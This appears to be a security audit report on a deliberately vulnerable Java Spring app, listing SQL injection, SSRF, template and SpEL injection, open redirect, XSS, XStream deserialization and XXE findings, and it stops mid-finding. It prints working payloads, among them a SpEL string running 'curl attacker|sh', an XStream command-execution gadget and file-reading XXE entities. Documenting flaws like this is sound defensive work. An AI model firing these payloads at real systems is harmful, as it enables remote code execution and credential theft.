### [HIGH] SQL Injection through MyBatis mapper call with user input (`/mybatis/vuln01`)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
    @GetMapping("/mybatis/vuln01")
    public List<User> mybatisVuln01(@RequestParam("username") String username) {
        return userMapper.findByUserNameVuln01(username);
    }
```
- **Explanation**: The raw `username` parameter is passed to a mapper method whose statement interpolates the value with `${}` (string substitution rather than `#{}` bind parameter), producing `select * from users where username = '<input>'`. Sending `?username=joychou' or '1'='1` returns all users; `union select` payloads return arbitrary query results in the JSON response body. No authentication or authorization check guards the endpoint.

### [HIGH] SQL Injection through MyBatis mapper call with user input (`/mybatis/vuln02`)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
    @GetMapping("/mybatis/vuln02")
    public List<User> mybatisVuln02(@RequestParam("username") String username) {
        return userMapper.findByUserNameVuln02(username);
    }
```
- **Explanation**: The parameter is injected into a `like '%${username}%'`-style statement (string substitution inside the LIKE literal), so a payload such as `?username=x' or '1'='1` breaks out of the quoted LIKE expression and yields the full `users` table or arbitrary `union select` results.

### [HIGH] SQL Injection via ORDER BY column injected from request parameter
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
    @GetMapping("/mybatis/orderby/vuln03")
    public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
        return userMapper.findByUserNameVuln03(sort);
    }
```
- **Explanation**: Column identifiers cannot be bound with `?`, so the `sort` parameter must be concatenated into the `ORDER BY` clause via `${}` in the mapper (`... order by ${sort} asc`). An attacker controls a raw SQL fragment: `?sort=(case when (select substring(password,1,1) from users limit 1)='a' then id else 1/0 end)` gives boolean-based blind extraction of any table, including credentials.

### [HIGH] Database password column exposed in HTTP response body
- **File**: `src/main/java/org/joychou/controller/SQLI.java:72`
- **CWE**: CWE-200
- **Evidence**:
```java
            while (rs.next()) {
                String res_name = rs.getString("username");
                String res_pwd = rs.getString("password");
                String info = String.format("%s: %s\n", res_name, res_pwd);
                result.append(info);
                logger.info(info);
            }
```
- **Explanation**: The handler reads the `password` column and returns `username: password` pairs verbatim in the HTTP response (`@RestController`), with no authentication or authorization check on the endpoint. Any remote user can request `/sqli/jdbc/sec?username=joychou` (or `/sqli/jdbc/vuln`) and obtain stored credential hashes/plaintext directly; combined with the injection points this becomes a trivial full-table credential dump. Credential material should never be selected or serialized to the client.

### [MEDIUM] Sensitive credential data written to application logs
- **File**: `src/main/java/org/joychou/controller/SQLI.java:74`
- **CWE**: CWE-532
- **Evidence**:
```java
                String info = String.format("%s: %s\n", res_name, res_pwd);
                result.append(info);
                logger.info(info);
```
- **Explanation**: Every username/password pair retrieved from the database is written to the application log at INFO level (also the constructed SQL at line 66 and the prepared-statement at line 110/152). Anyone with access to log files, log aggregation, or stdout capture (containers, CI systems, crash reporters) obtains valid credentials, and log-injection with newlines from user data can forge log entries.

### [MEDIUM] ORDER BY injection mitigated only by a blacklist SQL filter
- **File**: `src/main/java/org/joychou/controller/SQLI.java:242`
- **CWE**: CWE-184
- **Evidence**:
```java
    @GetMapping("/mybatis/orderby/sec04")
    public List<User> mybatisOrderBySec04(@RequestParam("sort") String sort) {
        return userMapper.findByUserNameVuln03(SecurityUtil.sqlFilter(sort));
    }
```
- **Explanation**: The unsafe `${sort}` substitution (see `/mybatis/orderby/vuln03`) is "fixed" by passing the value through `SecurityUtil.sqlFilter`, a denylist string filter. Denylists for SQL syntax are routinely bypassable with encoding/whitespace tricks and alternative constructs that are not in the blocklist (e.g. inline comments, `/*!...*/`, alternate keywords, `if()`/`extractvalue()` variants, backticks, or percent/unicode encodings), so the ORDER BY blind-injection primitive remains. The correct fix is a strict allowlist of permitted column names (mapped to fixed identifiers), not a filter on attacker-controlled input.

## src/main/java/org/joychou/controller/SSRF.java

## Findings

### [CRITICAL] Server-Side Request Forgery in `/ssrf/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The `url` request parameter is passed unvalidated to `URL.openConnection()`/`openStream()`. There is no scheme allow-list, no host allow-list and no private-IP/loopback blocking, and redirects are followed by default. An attacker can request `http://host/ssrf/urlConnection/vuln?url=file:///etc/passwd` to read local files, `?url=jar:file:///...`, `?url=ftp://...`, or `?url=http://169.254.169.254/latest/meta-data/` and `http://127.0.0.1:<port>/...` to reach internal services and cloud metadata, with the response body returned to the attacker (full-read SSRF).

---

### [CRITICAL] Server-Side Request Forgery and Arbitrary File Read in `/ssrf/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:119`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        ...
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);

            URL u = new URL(url);
            int length;
            byte[] bytes = new byte[1024];
            inputStream = u.openStream(); // send request
```
- **Explanation**: Any scheme supported by the JVM URL handler stream is accepted (`file`, `jar`, `ftp`, `http(s)`, `netdoc`), and the fetched bytes are streamed straight back to the caller. `?url=file:///etc/passwd` or `file:///app/application.yml` discloses arbitrary files readable by the service account; `?url=http://127.0.0.1:8080/...`/`http://169.254.169.254/...` turns the app into an internal proxy/port scanner. Additionally the attacker-controlled URL is concatenated into the `Content-Disposition` header without sanitisation, allowing attacker-chosen header content (and unquoted/unsafe filename) to be injected into the response.

---

### [HIGH] Server-Side Request Forgery in `/ssrf/HttpURLConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: Unlike the `/sec` variants, this endpoint never calls `SecurityUtil.startSSRFHook()` and performs no protocol/host validation, so the user-supplied URL is fetched directly with `followRedirects` enabled. An attacker can pivot to internal-only endpoints (admin panels, Redis/Elasticsearch on internal hosts, cloud metadata) and, through a redirect on an external host, bypass any network-level assumption; the response is returned to the attacker.

---

### [HIGH] Server-Side Request Forgery in `/ssrf/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: The URL parameter is handed to Apache HttpAsyncClient without any scheme/host restriction or SSRF hook. Requests to `http://localhost`, `http://127.0.0.1`, RFC1918 ranges or `169.254.169.254` are issued from the server and the body is echoed back, giving the attacker full read access to internal HTTP services.

---

### [HIGH] Server-Side Request Forgery in `/ssrf/restTemplate/vuln1` and `/ssrf/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }


    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: Both endpoints take an arbitrary URL and issue a server-side `RestTemplate` request returning the response body. `vuln2` additionally follows redirects, so even a naive host allow-list is defeated by an open redirect on an allowed host. An attacker can scan and read internal services, cloud metadata endpoints and any unauthenticated internal API.

---

### [HIGH] Server-Side Request Forgery in `/ssrf/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: `HttpUtil.get()` (Hutool) is invoked with a fully attacker-controlled URL and no `SecurityUtil` hook, protocol check or destination filtering. `?url=file:///etc/passwd` reads local files through Hutool's resource handling and `?url=http://127.0.0.1:xxxx/` reaches internal HTTP services; the result is returned in the HTTP response, making this a full-read SSRF.

---

### [HIGH] DNS Rebinding (TOCTOU) Bypass in `/ssrf/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-362
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: The safety check and the actual request are two separate DNS resolutions. An attacker authoritatively serves a hostname with a very short TTL: the first resolution (inside `checkSSRFWithoutRedirect`) returns a public IP so the check passes, and the second resolution (inside `HttpUtil.get`) returns `127.0.0.1` / `169.254.169.254`, so the real request hits an internal target — a classic time-of-check/time-of-use race that defeats the SSRF filter. The request also mutates the JVM-wide `networkaddress.cache.negative.ttl` security property to `0` on every call, disabling DNS negative caching for the whole application (a shared, attacker-triggerable global configuration change), and it never validates the scheme, so non-HTTP handlers can still be reached.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection leading to Remote Code Execution (Velocity `evaluate`)
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-94 (CWE-1336 Injection of Template Engine Code / Server-Side Template Injection)
- **Evidence**:
```
    @GetMapping("/velocity")
    public void velocity(String template) {
        Velocity.init();

        VelocityContext context = new VelocityContext();

        context.put("author", "Elliot A.");
        context.put("address", "217 E Broadway");
        context.put("phone", "555-1337");

        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
```
- **Explanation**: The `template` request parameter is taken directly from the HTTP query string and is handed to `Velocity.evaluate()` as the *template source*, not as data. `Velocity.evaluate()` compiles and executes the supplied string as a Velocity template, so an attacker fully controls the template logic and can reach Java classes through the context's reflection roots (`$class`, `$string`, or any object's `.getClass()` chain). Because no `SecureUberspector` / `Introspector` restrictions or `deniedMethodsList` are configured (plain `Velocity.init()` with default resource loader and default introspector), the attacker can invoke arbitrary static Java methods and therefore execute OS commands as the application user.

  Exploit (as documented in the code comment, unauthenticated GET):
  ```
  /ssti/velocity?template=#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("touch /tmp/pwned")
  ```
  Impact: full remote code execution / host compromise (command execution, file read/write, data exfiltration, pivot into internal network). The endpoint has no authentication or authorization check (`@RestController` mapping `/ssti/velocity` is publicly reachable), so any unauthenticated remote attacker can trigger it.

  Remediation: never pass user input as template source to `Velocity.evaluate()`; load trusted templates from disk/resource by key, or use a logic-less templating engine (e.g., Mustache/Thymeleaf with fixed templates). If dynamic evaluation is unavoidable, configure `SecureUberspector`/`RestrictedClass` introspection with a class/method denylist, disable `$class`, `$reflect`, and use a strict allowlist of variables.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] Spring Expression Language (SpEL) Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-95
- **Evidence**:
```java
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The HTTP request parameter `value` is passed verbatim into `SpelExpressionParser.parseExpression()` and immediately evaluated with a `StandardEvaluationContext` (the default). `StandardEvaluationContext` exposes the full SpEL type machinery, so an attacker can use type references and constructors to reach arbitrary Java code. Because the handler is mapped with `@RequestMapping` (all HTTP methods, no auth shown), any unauthenticated remote user can reach it, e.g. `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec(new String[]{"/bin/bash","-c","id > /tmp/out"}).toString()` or the documented payload `T(java.lang.Runtime).getRuntime().exec("open -a Calculator")`. Result: full remote code execution on the server with the privileges of the JVM process, plus data theft/tampering and lateral movement potential. The fix is to never parse user input as an expression, or at minimum to evaluate it with a restricted `SimpleEvaluationContext`.

### [CRITICAL] SpEL Template Injection via `TemplateParserContext` leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39`
- **CWE**: CWE-95
- **Evidence**:
```java
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: Untrusted input is parsed as a SpEL *template* (`TemplateParserContext`, i.e. `#{...}` / `${...}` segments) and then evaluated against an explicitly created `StandardEvaluationContext`, which permits bean/type references, constructors and method invocation. An attacker sends `#{T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/bash','-c','curl attacker|sh'})}` (or `${...}`) as the `value` parameter and the expression is evaluated server-side, yielding unauthenticated remote code execution and full compromise of the application host. Note that the explicit `new StandardEvaluationContext()` makes the unsafe evaluation context an intentional part of the flow; a restricted `SimpleEvaluationContext` (as used in `spel/sec`) would block type references.

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open Redirect via Spring `"redirect:"` view prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
    @GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view prefix with no validation or whitelist. An attacker can craft `http://host/urlRedirect/redirect?url=https://evil.tld` (or `url=//evil.tld`) and the application returns a 3xx with a `Location` header pointing to the attacker's site. Because the redirect originates from a trusted, same-origin URL, it is highly effective for phishing (the victim sees and clicks a legitimate-looking link), and it can be chained with OAuth/OIDC or SSO flows that allow this host as a `redirect_uri`, letting an attacker bounce or steal the authorization/code/token. Spring also collapses/normalizes some values, but absolute URLs and protocol-relative URLs are passed through untouched.

### [MEDIUM] Open Redirect via unvalidated `Location` header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
```
- **Explanation**: The `url` parameter is copied verbatim into the `Location` response header of a 301 response. `GET /urlRedirect/setHeader?url=https://evil.tld` makes the server issue a redirect to an arbitrary attacker-controlled destination, enabling credential/phishing attacks against users who trust the domain. Since the target is attacker-chosen, this also bypasses referer-based controls and can be used to poison caches/proxies if the response is cached. (Container-level CR/LF filtering mitigates raw response splitting, but the redirect itself is fully attacker-controlled.)

### [MEDIUM] Open Redirect via `HttpServletResponse.sendRedirect` with user input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The user-supplied `url` parameter is passed straight to `sendRedirect()` without any whitelist/scheme/host check. `GET /urlRedirect/sendRedirect?url=https://evil.tld` produces a 302 to the attacker's site from the trusted origin — a classic open redirect usable for phishing, OAuth `redirect_uri`/token leakage chaining, and bypassing URL-filtering allow-lists that trust this endpoint. Note that the same class contains a "safe" variant (`/sendRedirect/sec`) that calls `SecurityUtil.checkURL()`, proving the unfiltered handler is an unintended, unprotected copy of that logic.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected Cross-Site Scripting in `/xss/reflect`
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The raw `xss` request parameter is returned directly in the HTTP response body with no output encoding, sanitization, or `produces` restriction. When a victim's browser requests the endpoint with an `Accept` header allowing `text/html` (e.g. `http://host:8080/xss/reflect?xss=<script>alert(document.cookie)</script>`), Spring's content negotiation renders the response as HTML and the injected markup executes in the victim's origin. An attacker only needs to trick a user into clicking a crafted link (or embedding it in an image/iframe on any page) to run arbitrary JavaScript in the application's security context, leading to session/cookie theft, CSRF-token theft, defacement, or authenticated actions performed as the victim.

### [HIGH] Stored Cross-Site Scripting via unsanitized cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-79
- **Evidence**:
```java
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
...
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: `/xss/stored/store` persists an attacker-supplied, completely unsanitized parameter into a cookie (`store`), and `/xss/stored/show` later echoes that cookie value straight back into the response body without encoding. Because the payload is stored rather than supplied per-request, every subsequent visit to `/xss/stored/show` executes the script — a persistent XSS. The attacker can trigger the store endpoint with a payload (or force a victim to load a link/IMG that hits it), so the script runs in the victim's browser for the whole cookie lifetime, enabling credential/session theft and persistent actions on behalf of any user who opens the page. The lack of any content-type restriction on the response body makes HTML interpretation possible.

### [MEDIUM] Session-relevant cookie issued without `HttpOnly` / `Secure` / `SameSite` flags
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004
- **Evidence**:
```java
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
```
- **Explanation**: The cookie is created and added to the response without calling `setHttpOnly(true)`, `setSecure(true)` or setting a `SameSite` attribute (Spring Boot's `server.servlet.session.cookie.*` / response-header configuration does not apply to programmatically created cookies here). Since the same cookie value is reflected back into the page by `/xss/stored/show`, any injected script can read it via `document.cookie`, and the cookie is also transmitted over plain HTTP and can be attached to cross-site requests, amplifying the XSS and cookie-theft impact.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Remote Code Execution via XStream Insecure Deserialization (AnyTypePermission)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:29`
- **CWE**: CWE-502
- **Evidence**:
```
    @PostMapping("/xstream")
    public String parseXml(HttpServletRequest request) throws Exception {
        String xml = WebUtils.getRequestBody(request);
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
        return "xstream";
    }
```
- **Explanation**: The `/xstream` endpoint reads the raw HTTP request body and passes it directly to `XStream.fromXML()` with **no authentication and no type restrictions**. Calling `xstream.addPermission(AnyTypePermission.ANY)` explicitly re-enables the pre-1.4.7 behavior that XStream introduced type-hierarchy blocking (CVE-2013-7285 / CVE-2021-21344 … series) to stop, so *any* class on the classpath can be instantiated from the XML document. An unauthenticated attacker posts a crafted payload using XStream's converter mapping, e.g.

```xml
<dynamic-proxy conversion="com.thoughtworks.xstream.converters.basic.ToStringConverter">
  <dynamic-proxy>
    <interface>java.lang.Runnable</interface>
    <handler class="java.beans.EventHandler">
      <target class="java.lang.ProcessBuilder">
        <command><string>/bin/bash</string><string>-c</string><string>id > /tmp/pwn</string></command>
      </target>
      <action>start</action>
    </handler>
  </dynamic-proxy>
</dynamic-proxy>
```

or the classic `ProcessBuilder`/`EventHandler`/`javax.imageio`/`JdbcRowSetImpl` (JNDI → LDAP/RMI remote class loading) gadgets. Because the XML is parsed with `DomDriver`, entity-based SSRF/file reads (`<!DOCTYPE ...>` external entities) are additionally in play, and the returned response is not required for the payload to execute — this yields full remote code execution in the JVM/container context (credential theft, lateral movement, data exfiltration).

**Remediation**: Never deserialize untrusted input with an unrestricted XStream. Use a hardened parser instead (e.g., `XStream` ≥ 1.4.20 with an explicit `XStream.setupDefaultSecurity(xstream)` plus `allowTypes(...)` whitelist of only the expected DTOs such as `org.joychou.dao.User`, `xstream.denyTypes(...)` for known gadget packages, `NoWarningXStream`/`SafeXStream` from XStream's examples, or a non-Java-bindings format such as JSON with Jackson's default typing disabled). Additionally require authentication on this route and disable external-entity resolution in the underlying XML reader.

## src/main/java/org/joychou/controller/XXE.java

## Vulnerability Report — `src/main/java/org/joychou/controller/XXE.java`

### [CRITICAL] XML External Entity (XXE) with in-band data reflection in `DocumentBuilder`
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
            DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
            DocumentBuilder db = dbf.newDocumentBuilder();
            InputSource is = new InputSource(request.getInputStream());
            Document document = db.parse(is);  // parse xml

            // 遍历xml节点name和value
            StringBuilder buf = new StringBuilder();
            NodeList rootNodeList = document.getChildNodes();
            for (int i = 0; i < rootNodeList.getLength(); i++) {
                Node rootNode = rootNodeList.item(i);
                NodeList child = rootNode.getChildNodes();
                for (int j = 0; j < child.getLength(); j++) {
                    Node node = child.item(j);
                    buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
                }
            }
            return buf.toString();
```
- **Explanation**: The endpoint `POST /xxe/DocumentBuilder/vuln` parses the raw request body with a `DocumentBuilderFactory` created with default settings (DTDs and external general/parameter entities enabled). Because the parsed node text is written directly into the HTTP response body, this is a fully in-band (non-blind) XXE. An unauthenticated attacker can send e.g. `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r><a>&x;</a></r>` and receive the contents of any file readable by the JVM process (config files, `/proc/self/environ`, cloud credentials), or use `SYSTEM "http://internal-host:8080/"` entities for SSRF against internal services, and can trigger entity-expansion DoS (billion laughs). The `catch` block additionally returns `e.toString()` to the client, leaking internal paths/exception details, and calls `e.printStackTrace()`.

### [HIGH] XXE in `XMLReader` parser (`/xxe/xmlReader/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
            XMLReader xmlReader = XMLReaderFactory.createXMLReader();
            xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: `XMLReaderFactory.createXMLReader()` returns an Xerces reader with `disallow-doctype-decl`, `external-general-entities` and `external-parameter-entities` left at their permissive defaults. Attacker-supplied XML is parsed verbatim from the POST body, so external entity declarations are resolved: arbitrary local file disclosure (exfiltrated out-of-band via an attacker-controlled external DTD), SSRF to internal-only hosts, and XML/entity-expansion denial of service. The endpoint is reachable with no authentication.

### [HIGH] XXE in `XMLReader` obtained from unconfigured `SAXParserFactory` (`/xxe/XMLReader/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
            SAXParserFactory spf = SAXParserFactory.newInstance();
            SAXParser saxParser = spf.newSAXParser();
            XMLReader xmlReader = saxParser.getXMLReader();
            xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: Unlike the `/XMLReader/sec` handler, no features are set on the factory or on the reader before parsing. The `XMLReader` extracted from the default `SAXParser` resolves external DTD entities, so the classic XXE payloads (`<!ENTITY x SYSTEM "file:///...">`, external parameter entities for OOB exfiltration, `xi:include`-free SSRF) apply to unauthenticated POST bodies, leading to file disclosure, internal-network probing and DoS.

### [HIGH] XXE in JDOM2 `SAXBuilder` (`/xxe/SAXBuilder/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
            SAXBuilder builder = new SAXBuilder();
            // org.jdom2.Document document
            builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: A default-constructed JDOM2 `SAXBuilder` does not disable DOCTYPE declarations or external entities (unlike the sibling `/SAXBuilder/sec` handler which sets the three hardening features). Attacker-controlled XML in the POST body is parsed, so external entities are expanded: local file read (exfiltrated through an external DTD), SSRF to internal services, and entity-expansion DoS.

### [HIGH] XXE in dom4j `SAXReader` (`/xxe/SAXReader/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
            SAXReader reader = new SAXReader();
            // org.dom4j.Document document
            reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j's `SAXReader` is created with permissive defaults (no `disallow-doctype-decl`, external general/parameter entities enabled), while the `/SAXReader/sec` variant explicitly hardens it. Posting a document with a `<!DOCTYPE ... [<!ENTITY ... SYSTEM "file:///etc/passwd">]>` declaration causes the parser to read arbitrary local files and issue outbound requests (SSRF), and allows recursive-entity DoS. No authentication is required.

### [HIGH] XXE in JAXP `SAXParser` (`/xxe/SAXParser/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
            SAXParserFactory spf = SAXParserFactory.newInstance();
            SAXParser parser = spf.newSAXParser();
            parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The factory is used without any feature hardening (contrast with `/SAXParser/sec`), so the underlying Xerces parser resolves external entities from the attacker-supplied XML. This enables arbitrary file read (out-of-band via an attacker DTD), SSRF against internal endpoints, and billion-laughs/entity-expansion denial of service from a single unauthenticated POST.

### [HIGH] XXE in Apache Commons Digester (`/xxe/Digester/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
            Digester digester = new Digester();
            digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `commons-digester3` `Digester` builds its own SAX parser without disabling DTDs/external entities (the `/Digester/sec` handler sets the three hardening features explicitly). Attacker-supplied XML with an external entity declaration is therefore parsed with entity resolution enabled, yielding local file disclosure via out-of-band exfiltration, SSRF to internal hosts, and DoS.

### [HIGH] XXE / file disclosure via XInclude-enabled `DocumentBuilderFactory` (`/xxe/DocumentBuilder/xinclude/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
            DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
            dbf.setXIncludeAware(true);   // 支持XInclude
            dbf.setNamespaceAware(true);  // 支持XInclude
            DocumentBuilder db = dbf.newDocumentBuilder();
            StringReader sr = new StringReader(body);
            InputSource is = new InputSource(sr);
            Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude processing is explicitly enabled on a factory whose external-entity features are left at their permissive defaults, and the parsed tree contents are then handed to `response()`. An attacker can inject `<xi:include href="file:///etc/passwd"/>` (or `xi:include` with a base pointing at an internal URL) to have the server read local files / perform requests to internal resources, with the resolved node values written to the application log. Combined with the enabled DTD handling, full classic XXE payloads also apply. This is an unauthenticated server-side file-read/SSRF primitive.

### [MEDIUM] XInclude remains enabled in the “secure” `DocumentBuilder` handler (`/xxe/DocumentBuilder/xinclude/sec`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:319`
- **CWE**: CWE-611
- **Evidence**:
```java
            DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();

            dbf.setXIncludeAware(true);   // 支持XInclude
            dbf.setNamespaceAware(true);  // 支持XInclude
            dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
            dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
            dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
```
- **Explanation**: `disallow-doctype-decl` only blocks DTD-based entity expansion; it does **not** stop XInclude processing, which is still explicitly switched on here. An attacker can therefore post `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/shadow" parse="xml"/></foo>` (or an `http://internal-host/` target) and have the server fetch and inline the resource, whose values are then logged by `response()`. The endpoint is presented as hardened but still provides an unauthenticated file-read/SSRF primitive — developers copying this pattern get a false sense of security.

### [HIGH] XXE via `DocumentHelper.parseText` (dom4j < 2.1.1) (`/xxe/DocumentHelper/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
            String body = WebUtils.getRequestBody(req);
            DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: The handler itself performs no hardening and relies solely on a dom4j version ≥ 2.1.1 to be safe (as its own comment states). With any dom4j version below 2.1.1 on the classpath, `DocumentHelper.parseText` resolves external entities, so an unauthenticated POST with a `SYSTEM "file://…"` / external-parameter-entity payload yields file disclosure, SSRF to internal services, and entity-expansion DoS. This is a version-dependent, configuration-driven injection sink with no in-code mitigation.

### [MEDIUM] Attacker-controlled XML bound through message converter (CVE-2018-1259 path)
- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```java
        @PostMapping(value = "/xmlbeam/vuln")
        HttpEntity<String> post(@RequestBody UserPayload user) {
            try {
                logger.info(user.toString());
                return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: This handler is annotated `@ProjectedPayload`, so Spring negotiates XML content types and deserializes the request body with the XML/XMLBeans-based converters, which delegate to the vulnerable XmlBeam/Woodstox-family XML parsing stack referenced by the in-code `CVE-2018-1259` comment. Posting `Content-Type: application/xml` with external entity declarations causes the server to resolve attacker-chosen URIs, giving unauthenticated SSRF and local file disclosure against the JVM process, and enabling entity-expansion DoS. The exposure depends on the vulnerable library versions declared in the build, but the sink is an unauthenticated, externally reachable endpoint with no input validation or content-type restriction.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE via untrusted OOXML (XLSX) file parsed by vulnerable Apache POI
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
